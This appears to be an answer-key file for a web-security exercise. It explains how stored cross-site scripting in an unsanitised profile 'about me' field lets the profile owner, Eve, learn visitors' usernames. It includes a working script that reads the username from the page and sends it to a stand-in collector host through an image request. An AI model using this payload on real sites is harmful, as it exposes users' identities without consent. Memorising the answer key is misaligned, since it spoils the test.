**/app/answers/A.md**

---

## Privacy Violation – How Eve can learn the usernames of visitors to her profile  

### 1. Pre‑conditions supplied by the vulnerable site  

| Property | Security implication |
|----------|----------------------|
| **HTML is accepted unfiltered** in the *about me* field. | Eve can inject arbitrary markup and script code that will be rendered in the *profile page* of every visitor. |
| **Logged‑in users see their own username** somewhere in the DOM (e.g. `\<span id="username">alice\</span>`). | The username is available to any script that runs in the same page, because it is not hidden behind a `HttpOnly` flag or a same‑origin‑restricted API. |
| **Same‑origin policy** applies to `friendly.com`. | JavaScript that originates from `friendly.com` (the injected script) runs with the full privileges of the victim’s session (can read the DOM, make requests to any origin, etc.). |

### 2. Attack outline  

1. **Eve creates a malicious *about me* payload** that contains a `<script>` element (or an event‑handler attribute) which is executed when a user loads her profile page.  
2. The script **locates the element that holds the logged‑in user’s name** (by `id`, `class`, or any other selector).  
3. The script **exfiltrates the extracted name** to a server under Eve’s control (e.g. by creating an `Image` object or using `fetch`).  
4. When a victim visits Eve’s profile, the script runs in the victim’s browser, reads the victim’s username, and sends it to Eve.  
5. Eve collects the usernames from the incoming HTTP requests on her server, thereby learning **exactly who has visited her profile**.

### 3. Concrete example  

Assume the username is rendered as:

```html
<span id="user-name">bob</span>
```

Eve inserts the following into her *about me* section:

```html
<script>
  // 1 – obtain the visible username
  var name = document.getElementById('user-name').textContent;

  // 2 – silently send it to Eve’s collector
  var img = new Image();
  img.src = 'https://eve-collector.example.com/steal?user=' + encodeURIComponent(name);
</script>
```

*Why this works*  

* The `<script>` tag is interpreted by the browser because the site does **not** sanitise the *about me* HTML.  
* The script executes **in the security context of `friendly.com`**, therefore it can read any element of the page, including the `#user-name` span that contains the logged‑in user’s name.  
* Creating an `Image` with a foreign `src` triggers a **GET request** to Eve’s domain; the browser does not enforce CORS for image loads, so the request succeeds and carries the username as a query string.  
* The request is sent **without user interaction**, invisible to the victim, making the attack stealthy.

### 4. Security reasoning  

* **Confidentiality breach** – The username is information that the platform explicitly hides from the profile owner (“a user cannot know who visited his profile”). By virtue of the XSS, the attacker turns the victim’s own browser into an oracle that reveals that hidden data.  
* **Violation of the same‑origin policy** – The policy protects data between origins, but it does **not** prevent a script that originates from the trusted site (`friendly.com`) from accessing that site’s own data. XSS subverts this guarantee.  
* **No authentication required** – Eve does not need any credentials; the mere act of visiting the profile triggers the exploit and the exfiltration is automatic.

### 5. Summary of the attack flow  

| Step | Action performed by Eve’s payload | Effect on victim’s browser |
|------|-----------------------------------|----------------------------|
| 1 | Locate username element (`document.getElementById`) | Reads the victim’s displayed username |
| 2 | Encode and embed the name in a remote URL (`img.src = …`) | Sends a network request to Eve’s server containing the username |
| 3 | Server logs the request | Eve now knows the identity of the visitor |

Thus, by exploiting the unsanitised HTML field, Eve can discover **the exact usernames of every user who views her profile**, constituting a clear privacy violation.
